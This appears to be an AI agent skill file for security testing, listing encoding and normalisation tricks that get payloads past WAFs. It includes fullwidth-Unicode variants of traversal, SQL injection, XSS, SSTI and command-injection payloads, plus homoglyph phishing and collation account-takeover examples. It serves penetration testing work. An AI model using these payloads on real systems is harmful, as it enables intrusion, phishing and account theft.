---
name: encoding-transformations
description: "Encoding/normalization bypass gadgets. Use when a filter/WAF blocks a payload but the app normalizes or decodes input afterward (Unicode NFKC, punycode, base64, overlong UTF-8)."
metadata:
  user-invocable: "true"
---

# Encoding and Transformations

## Shortcut
When a filter blocks your payload, hide it behind a transform the app applies *after* filtering. Fullwidth/compatibility Unicode chars that NFKC-normalize to ASCII slip `<`, `'`, `{{`, `/` past WAFs. Punycode/homoglyph domains and MySQL's loose collation enable account/email collisions. Base64 smuggles payloads into fields that decode them. First find the transform: send `Ａ` (U+FF21) in a field you can read back. Comes back as `A`: normalised. Then a blocked word with one wide letter: passes the filter?

## Detection
- Submit a fullwidth variant (`＜img＞`) and see if it renders as `<img>` after normalization.
- For collisions: register a variant of your second account's name and see whether login or reset takes it for that account. Lookalikes from other alphabets (Cyrillic а) don't become Latin under NFKC; compatibility forms (ａ ⓐ) do, and so do case changes: `ı` upper-cases to `I`, `ſ` to `S`, the Kelvin sign `K` lower-cases to `k`.
- False positives: if the app filters *after* normalization, the gadget won't help. Confirm the decoded/normalized value is what reaches the sink.

## Payloads
Unicode NFKC gadgets (payload -> after normalization):
```
‥/‥/‥/etc/passwd      (U+2025)   -> ../../../etc/passwd
＇ or ＇1＇=＇1         (U+FF07)   -> ' or '1'='1
＜img src=a onerror=x＞ (U+FF1C/1E) -> <img src=a onerror=x>
﹛﹛7*7﹜﹜             (U+FE5B)   -> {{7*7}}
＆＆whoami            (U+FF06)   -> &&whoami
shell.ｐʰｐ            (U+FF50..)  -> shell.php
```
Check what a target normalizes to:
```py
import unicodedata; [print(f, unicodedata.normalize(f, s)) for f in ("NFC","NFKC","NFKD")]
```
Punycode / MySQL collation collision:
```
раypal.com -> xn--ypal-43d9g.com      # homoglyph phishing / OAuth
SELECT 'admin' = 'admın';             # loose collation may return 1 -> reset ATO
```
Windows programs that use the old ANSI calls map wide letters too: `＂` becomes `"`, `／` becomes `/` (best fit).
Base64 smuggle: `echo -n "<payload>" | base64` into fields the backend base64-decodes.

## Bypasses
- Double/mixed encoding when one decode pass happens before the filter.
- Overlong UTF-8 (`%c0%ae` = `.`, `%c0%af` = `/`): only very old servers; today's decoders refuse it.

## Escalation & Impact
- Turns a "blocked" payload into a working XSS/SQLi/SSTI/traversal; proof and impact are those of the underlying bug, with the plain payload refused beside it.
- Collisions of names -> account takeover via reset/OAuth linking; prove it with two accounts of yours.
- Do not report: a normalised letter, or a lookalike domain, without what it gives.

## Tools
- CyberChef (Magic / NFKC), [unisub](https://github.com/tomnomnom/hacks/tree/master/unisub), jlajara Unicode WAF-bypass notes.

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Encoding%20Transformations
- https://jlajara.gitlab.io/Bypass_WAF_Unicode
